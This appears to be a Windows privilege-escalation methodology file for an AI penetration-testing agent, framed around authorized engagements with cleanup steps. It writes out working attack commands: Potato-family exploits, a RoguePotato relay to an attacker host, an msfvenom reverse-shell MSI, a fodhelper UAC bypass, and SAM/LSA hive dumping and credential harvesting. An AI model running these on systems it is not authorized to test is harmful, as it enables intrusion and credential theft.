
# Windows Privesc — Local Privilege Escalation

Scope/ROE and severity caveats: see `skill_load('internal-methodology')`. File-specific: kernel
exploits are crash-prone; UAC-bypass and Potato-family techniques create
processes/services/pipes that leave artifacts and can trip EDR; SAM/SECURITY hive
exports are client secrets — handle with care.

**Family boundary**: *local* Windows privesc on a single host. If the escalation
depends on AD membership (Kerberoasting, ACL abuse, delegation, ADCS templates, GPO
abuse), that's the `ad-*` family — `ad-methodology` (`skill_ref('ad-methodology', 'recon')`),
`skill_ref('ad-methodology', 'kerberos')`, `skill_ref('ad-methodology', 'credential-access')`, `skill_ref('adcs-methodology', 'adcs-enumeration')`. Remote
access *to* the host → `skill_ref('internal-methodology', 'remote-access')`/`skill_ref('internal-methodology', 'file-services')`.
Pivoting once elevated → `skill_ref('internal-methodology', 'pivot-ligolo-chisel')`.

## Scope

- **Enumeration** — WinPEAS, Seatbelt, PowerUp/PrivescCheck, manual systeminfo/whoami /priv/accesschk.
- **Service / task** — unquoted service paths, weak service/binary/registry DACLs, service-restart-triggered SYSTEM exec; scheduled-task weak file/binary permissions + task-triggered exec; MSI repair actions, unqualified task/service binary names, link-following cleanup (`references/windows-privileged-components.md`).
- **Token / MSI / DLL / UAC** — SeImpersonatePrivilege/SeAssignPrimaryTokenPrivilege via Potato family (JuicyPotato, PrintSpoofer, RoguePotato, GodPotato) + SeBackup/SeRestore/SeTakeOwnership/SeDebug/SeLoadDriver; AlwaysInstallElevated MSI; DLL hijacking/search-order; UAC bypass (auto-elevating binaries, fodhelper/eventvwr registry hijacks).
- **Credential hunting** — SAM/SYSTEM/SECURITY hive extraction, unattend.xml/sysprep/panther, saved RDP/WiFi/PuTTY, PowerShell history, registry autologon, cached WinSCP/FileZilla.
- **Kernel** — patch-level correlation before a crash-prone local kernel exploit. AD-specific escalation (Kerberos delegation, ACL abuse, ADCS templates, GPO) → `ad-*`.

## Enumeration

Automated tooling first — note each uploads a binary/script to the target and runs broadly, itself a detection surface on an EDR-monitored host.

```powershell
# WinPEAS — broadest coverage, color-coded by likely impact
.\winPEASx64.exe quiet

# Seatbelt — safety-and-audit-oriented, useful for granular checks
.\Seatbelt.exe -group=all

# PowerUp — PowerShell, service/AlwaysInstallElevated/token-focused
Import-Module .\PowerUp.ps1; Invoke-AllChecks

# PrivescCheck — actively maintained PowerUp successor
Import-Module .\PrivescCheck.ps1; Invoke-PrivescCheck
```

Manual checks when tooling isn't an option or needs confirmation:

```cmd
systeminfo                                   :: OS build/patch level
whoami /priv                                 :: enabled/disabled privileges on the current token
whoami /groups                               :: group SIDs — check for high-privilege groups
Get-HotFix | Sort-Object InstalledOn     :: installed patches (WMIC gone on Win11 24H2+/Server 2025); cross-reference against known LPEs
accesschk.exe -uwcqv "Users" *                :: services a low-priv user can modify (Sysinternals)
```

## Service Misconfiguration

**Unquoted service paths** — a service binary path containing spaces and
no surrounding quotes lets Windows try each space-delimited segment as an
executable in turn; if any parent directory is writable, drop a binary
there matching that segment name:

```cmd
Get-CimInstance Win32_Service | Where-Object {$_.PathName -notmatch '^"' -and $_.PathName -notmatch '^C:\\Windows\\'} | Select-Object Name,PathName,StartMode   :: unquoted service paths (same query WMIC did; WMIC removed/optional on Win11 24H2+/Server 2025)
:: e.g. C:\Program Files\Some App\service.exe -> tries C:\Program.exe, C:\Program Files\Some.exe, ...
```

**Weak service/binary/registry DACLs** — a service is only as strong as
the ACLs on its binary, its own service object, and its registry key:

```cmd
accesschk.exe -uwcqv "Users" servicename                     :: can Users reconfigure the service?
accesschk.exe -uwqv "C:\Path\To\Binary.exe"                  :: can Users overwrite the binary?
sc qc servicename                                             :: service config, including BINARY_PATH_NAME
sc config servicename binpath= "C:\evil.exe"                  :: reconfigure if SERVICE_CHANGE_CONFIG granted
sc start servicename                                           :: trigger — runs as the service's configured account, often SYSTEM
```

`icacls "C:\Path\To\Binary.exe"` is the quicker one-off check for
`(F)`/`(M)`-level write access from a low-privileged group on either the
binary or its containing directory.

## Scheduled Tasks

Weak permissions follow the same pattern as services — a task running as
SYSTEM/admin whose target binary or script is writable by the current
user is a direct privesc path:

```cmd
schtasks /query /fo LIST /v                    :: list all tasks with run-as context
icacls "C:\Path\To\TaskTarget.exe"              :: check writability of the task's target
```
Overwrite the target, then either wait for the natural trigger or force it
with `schtasks /run /tn "taskname"` if permitted.

## Token Privilege Abuse

`whoami /priv` enabled-but-underused privileges are a direct escalation
signal — most are irrelevant without a specific abuse chain, but a handful
are near-guaranteed SYSTEM:

| Privilege | Abuse |
|---|---|
| `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` | Potato-family: coerce a SYSTEM-owned token via a local NTLM/COM/RPC trick, impersonate it |
| `SeBackupPrivilege` | Read any file regardless of DACL (bypasses ACLs for backup ops) — dump SAM/SYSTEM/NTDS directly |
| `SeRestorePrivilege` | Write any file regardless of DACL — overwrite a SYSTEM-run binary/service |
| `SeTakeOwnershipPrivilege` | Take ownership of any object, then grant self full control |
| `SeDebugPrivilege` | Open a handle to any process (including SYSTEM ones) — dump LSASS, inject |
| `SeLoadDriverPrivilege` | Load an arbitrary (signed or exploitably-vulnerable) kernel driver |

**Potato family** — service accounts (`NETWORK SERVICE`/`LOCAL SERVICE`)
commonly hold `SeImpersonatePrivilege` without SYSTEM; these coerce a
SYSTEM authentication locally (via a spoofed OXID resolver/COM
marshalling trick or a captured NTLM negotiation) and impersonate the
resulting token:

```cmd
:: JuicyPotato — pre-1809/2019 patch; needs a valid CLSID for the target build
JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -t * -c {CLSID}

:: PrintSpoofer — abuses the Print Spooler's RPC; works on patched modern builds where JuicyPotato doesn't
PrintSpoofer.exe -i -c cmd.exe

:: RoguePotato — for hosts where the Spooler is disabled, relays via a redirected RPC to an attacker-controlled machine
RoguePotato.exe -r $ATTACKER_IP -e "cmd.exe" -l 9999

:: GodPotato — current-generation, broadest build coverage (Windows Server 2012–2022)
GodPotato.exe -cmd "cmd /c whoami"
```
Try in roughly that order against an unknown patch level — GodPotato has
the widest modern coverage; fall back to the others if it fails or isn't
available.

**SeBackup/SeRestore direct file abuse** (no third-party tool needed):

```cmd
:: SeBackup — bypass ACLs to read the hives directly
reg save hklm\sam C:\temp\sam.hive
reg save hklm\system C:\temp\system.hive
:: crack offline with secretsdump.py -sam sam.hive -system system.hive LOCAL
```

## Built-in groups that grant SYSTEM or secrets

Read membership from `whoami /groups`; for a domain group, `net group "<GROUP>" /domain` or `net localgroup "<GROUP>" /domain`. Backup, Server and Print Operators of a domain act on its domain controllers: each is a route to Domain Admin. A group marked `deny only`, or a privilege missing from `whoami /priv`, means a filtered token: open an elevated console or a new logon before concluding.

**Event Log Readers — logs hold passwords typed by admins**

**Signal:** `S-1-5-32-573` in `whoami /groups`.
**Where:** the host whose local group holds you; every domain controller when it is the domain's group. Remotely over the Event Log RPC interface, if the firewall allows Remote Event Log Management.
**Test:** read-only; add `-ComputerName <HOST>` for a remote one.

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688} -MaxEvents 5000 | Where-Object {$_.Properties[8].Value -match '(?i)pass|pwd|/user:|/p:| -p '} | Select-Object TimeCreated,@{n='Cmd';e={$_.Properties[8].Value}}
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104} -MaxEvents 5000 | Where-Object {$_.Message -match '(?i)password|securestring|credential'} | Select-Object TimeCreated,Message
```

**Proof:** a command line or script block holding a secret (`record_cred`; using it is `cred-use`). 4624, 4672 and 4648 also show which privileged accounts log on from where.
**Not it:** 4688 with an empty command line, or no 4688 at all: the audit policy does not record it. An access error on one log is that log's ACL: try the others.
**Siblings:** the archive of an event collector (`ForwardedEvents`); on Windows 11, passkey login responses, which an ordinary local user can read too: `skill_ref('web-auth', 'passkeys-webauthn')` § "A passkey login response".

**Backup Operators — read any file of a domain controller**

**Signal:** `SeBackupPrivilege` and `SeRestorePrivilege` in `whoami /priv`.
**Test:** on the DC, the DiskShadow and `robocopy /B` route to `ntds.dit`: `skill_ref('ad-methodology', 'credential-access-ntds')`. Without a session there, impacket's `reg.py` (`save` per hive, or `backup`) writes the `SYSTEM` and `SECURITY` hives to a share the DC can write to; it needs the Remote Registry service running. Both are `state-change`: record the shadow copy and each file, and delete them.
**Proof:** `secretsdump.py -system SYSTEM -security SECURITY LOCAL` prints the DC's machine account, whose hash allows DCSync (`cred-use`).
**Not it:** a refused `copy`: only a tool that opens files with backup semantics uses the privilege. A file in use needs the shadow copy.
**Siblings:** `SeRestorePrivilege` writes any file: a service's binary, a registry key.

**Server Operators — service control on a domain controller**

**Signal:** membership; the group exists only in a domain and acts on its domain controllers.
**Test:** read-only first: `sc.exe \\<DC> sdshow <service>` and look for `;;;SO)` with `DC` (change configuration) and `RP` (start); `sc.exe \\<DC> qc <service>` for a service that runs as `LocalSystem`. Pick one that is stopped and that nothing depends on (`sc.exe \\<DC> enumdepend <service>`). Then, as `state-change`: record `binPath`, start type and state, `sc.exe \\<DC> config <service> binPath= "cmd /c whoami > C:\Windows\Temp\<canary>.txt"`, `sc.exe \\<DC> start <service>`, restore the three values, delete the file and read the configuration back.
**Proof:** the canary holds `nt authority\system`. Error 1053 at the start is expected: the command is not a service.
**Not it:** a service without that ACE, or one that runs under a lesser account.
**Siblings:** service DACL backdoors (`references/windows-persistence-elevated.md`).

**Print Operators — a driver loaded on a domain controller**

**Signal:** `SeLoadDriverPrivilege` in an elevated `whoami /priv`; the group may log on locally to a DC.
**Test:** read-only: the build, whether the vulnerable-driver blocklist and HVCI run (`msinfo32`), and whether you can create a key under `HKLM\SYSTEM\CurrentControlSet\Services` (read its ACL). `NtLoadDriver` needs a service key. From build 17134 test first, on an owned VM of the same build, whether it still takes one under `HKCU`; if it does not and `HKLM` is closed to you, the route stops there.
**Proof:** a harmless signed driver loads under your account (`state-change`; unload it, delete the file and the key). Going on to SYSTEM needs a vulnerable driver, which can crash the DC: `references/windows-evasion-policy.md` § EDR agent tampering & BYOVD, operator sign-off first.
**Not it:** a load refused by the blocklist: the privilege is still held, report it as such.

**DnsAdmins — a plug-in DLL in the DNS service**

**Signal:** membership, and DNS running on a domain controller.
**Test:** read-only: `dnscmd <DC> /info /serverlevelplugindll`. A value already set is somebody's plug-in: report it and do not overwrite it. Then see whether you may restart the service: `sc.exe \\<DC> sdshow dns`; without that right the DLL waits for the next restart. Try the DLL on an owned DC of the same build before the client's: it must export `DnsPluginInitialize`, `DnsPluginCleanup` and `DnsPluginQuery`, or DNS may not start and the domain loses name resolution. The owned DC also shows whether that build takes the setting and the path. On the client, `state-change` with an agreed time: `dnscmd <DC> /config /serverlevelplugindll \\<HOST>\<share>\<canary>.dll`, restart DNS, then `dnscmd <DC> /config /serverlevelplugindll` with no path clears it; restart again and resolve a name.
**Proof:** the DLL writes a canary as SYSTEM. The DC's machine account fetching the file shows only that the path was read.
**Not it:** a value accepted with no restart since; a DNS server that is not a domain controller gives that host only.

**Hyper-V Administrators — read the guests' disks**

**Signal:** `S-1-5-32-578`; the group is local to each host, so the directory does not show it. `Get-VM` answers without elevation.
**Where:** a host whose guest is a domain controller: check with ports 88 and 389, not with the VM's name.
**Test:** read-only: `Get-VM | Get-VMHardDiskDrive | Select-Object VMName,Path` and `Get-VM | Get-VMSecurity | Select-Object VMName,TpmEnabled,Shielded`. Then agree a time and a destination with room for the whole disk, and `Export-VM -Name <VM> -Path <DIR>` (`state-change`; it works on a running guest and loads the storage). Mount the exported VHDX read-only on a machine of yours, take `Windows\NTDS\ntds.dit` and `Windows\System32\config\SYSTEM`, and delete the export.
**Proof:** `secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL` lists the domain's accounts; for another guest, the same with its `SAM` and `SECURITY` hives.
**Not it:** a running VHDX that will not copy: export instead. `TpmEnabled` true often means BitLocker inside the guest, `Shielded` true a disk the host cannot read: report the export without the content.
**Siblings:** a standard checkpoint (`Set-VM -CheckpointType Standard`, `state-change`, restore the type) writes the guest's memory to a `.vmrs` file; `Copy-VMFile` writes into a guest once Guest Service Interface is on. SYSTEM on the host through the hard link `vmms.exe` follows when a VM is deleted: test first with `cmd /c mklink /H C:\Users\Public\<canary>.ini C:\Windows\win.ini`; "Access is denied" closes it, otherwise delete the link. Other hypervisors: `skill_ref('internal-methodology', 'hypervisors')`.

**Distributed COM Users and Performance Log Users — remote activation in another user's session**

**Assumption:** the groups only monitor performance or call harmless components.
**Signal:** membership on a server where someone privileged is logged on (`quser /server:<HOST>`), and an AppID that runs as the interactive user:

```powershell
Get-ChildItem HKLM:\SOFTWARE\Classes\AppID | Get-ItemProperty -ErrorAction SilentlyContinue | Where-Object {$_.RunAs -eq 'Interactive User'} | Select-Object PSChildName,'(default)'
```

**Test:** read the launch and activation permission of each with OleViewDotNet, or `LaunchPermission` in the AppID key; without it the machine default applies. Then activate one harmless class (`state-change`: it starts a process in that user's session): `[activator]::CreateInstance([type]::GetTypeFromCLSID('<CLSID>','<HOST>'))`. Coercing that user's authentication and relaying it need their own approval: `skill_ref('ad-methodology', 'relay-lateral-movement')`.
**Proof:** the class's process runs under the logged-on user on `<HOST>` while your account only holds the group.
**Not it:** `0x80070005` is the permission, `0x800706BA` the network; a list of trace sessions read remotely is not execution. For Performance Log Users, test whether you can create a data collector set (`logman create counter <canary> -s <HOST> -c "\Processor(_Total)\% Processor Time"`, then `logman delete <canary> -s <HOST>`): expect it to need local administrator.
**Siblings:** DCOM execution with administrator rights (`skill_ref('ad-methodology', 'relay-host-to-host')`).

## AlwaysInstallElevated

If both registry values are set, any user can install an MSI that runs
with SYSTEM privileges — no admin check on install:

```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
:: both must show AlwaysInstallElevated = 1
```
```bash
# $LISTENER_PORT: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
# catch per skill_ref('internal-methodology', 'c2-shells')
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$IP LPORT=$LISTENER_PORT -f msi -o evil.msi    # exec-safe form: `skill_ref('internal-methodology', 'exec-safe-tools')`
```
```cmd
msiexec /quiet /qn /i evil.msi
```

## DLL Hijacking / Search-Order Abuse

A process loading a DLL by name searches a defined order (app dir, system dirs, PATH); a same-named DLL dropped in an earlier writable dir gets loaded in that process's context:

```cmd
:: Process Monitor filtered on Result = NAME NOT FOUND, Path ends with .dll — surfaces exactly what's being searched for and missing
:: PowerUp's Write-HijackDll / Find-PathHijack automate discovery
```
Impact depends entirely on what process loads the DLL and its running
context — a SYSTEM service loading a hijackable DLL is the target case.
A SYSTEM task or service that resolves an unqualified name (`powershell.exe`) through
`Path` is the same search-order class — `references/windows-privileged-components.md`.

## UAC Bypass

Relevant once local admin group membership is held but the current token
is a filtered (non-elevated) one — UAC bypasses run an attacker binary
through an auto-elevating trusted binary that doesn't itself prompt:

```cmd
:: fodhelper — registry-hijack pattern common to several auto-elevating binaries
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "C:\evil.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /f
fodhelper.exe
```
`eventvwr.exe`, `computerdefaults.exe`, and `sdclt.exe` follow variants of
the same registry-hijack pattern against different auto-elevate binaries;
UACMe catalogues the current full set of known bypass methods by
technique ID. This class needs auto-elevation: with **Administrator Protection**
enabled (Windows 11 policy; Microsoft switched the feature off as of 1 Dec 2025 over a
compatibility issue — verify on the host) it prompts instead of crossing the boundary —
remaining surface in `references/windows-privileged-components.md`.

## Credential Hunting

**SAM/SYSTEM/SECURITY hive extraction** (requires admin or `SeBackup`,
see above):

```cmd
reg save hklm\sam C:\temp\sam.hive
reg save hklm\system C:\temp\system.hive
reg save hklm\security C:\temp\security.hive     :: LSA secrets, cached domain creds
```
```bash
secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL
```

**Filesystem/registry credential leftovers**:

```cmd
:: unattend/sysprep — plaintext or base64 local admin creds from imaging
dir /s /b C:\Windows\Panther\Unattend.xml C:\Windows\Panther\Unattend\Unattend.xml C:\unattend.xml
type C:\Windows\Panther\Unattend.xml

:: PowerShell history — commands including any typed creds
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt

:: registry autologon
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword

:: saved RDP connections (not the creds themselves, but targets — pairs with Credential Manager)
reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers"

:: Wi-Fi profiles — stored keys are recoverable per-profile
netsh wlan show profile
netsh wlan show profile name="SSID" key=clear

:: Credential Manager — vault, if unlocked in the current session context
cmdkey /list
runas /savecred /user:admin cmd.exe            :: reuse a saved credential without seeing it

:: third-party client configs holding stored creds
dir /s /b *.ovpn *config.xml sitemanager.xml    :: FileZilla sitemanager.xml, WinSCP registry, OpenVPN configs
```
Manual checks confirm tool-reported hits.

## Kernel Exploits

Local kernel exploits (e.g. the Windows Common Log File System driver
CVEs, print spooler-adjacent kernel bugs) are a fallback when no
misconfiguration-based path exists — correlate `systeminfo`'s
build number and installed KBs (`Get-HotFix`; WMIC `qfe list` is removed/optional on Win11 24H2+/Server 2025) against the target CVE's
patched build before attempting one. Watson and Sherlock (PowerShell)
automate this correlation. Treat as exploitative and crash-prone — flag
before running, and prefer any misconfiguration-based path found above.

No build-matching playbook here beyond Watson/Sherlock correlation; kernel CVE
PoCs are version-specific. A build/KB set that matches a candidate kernel
CVE goes to the `cve` helper for its PoC (`skill_load('internal-methodology')` → Version-specific
vulnerabilities).

## Next steps

A SQL Server on the host (sysadmin, impersonation, or its service account) holds credentials of its own: credential objects, Agent proxies, linked-server logins → `skill_ref('internal-methodology', 'databases-mssql')` (MSSQL, Stored credentials).

Once SYSTEM/local admin is achieved, dump credentials from LSASS/SAM (see
Credential Hunting above, or `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`) if the box is
domain-joined and the goal is domain credential material) and hand off to
`skill_ref('internal-methodology', 'pivot-ligolo-chisel')` to pivot from this host onward. Harvested-
credential handling notes and severity framing → `skill_load('internal-methodology')`.
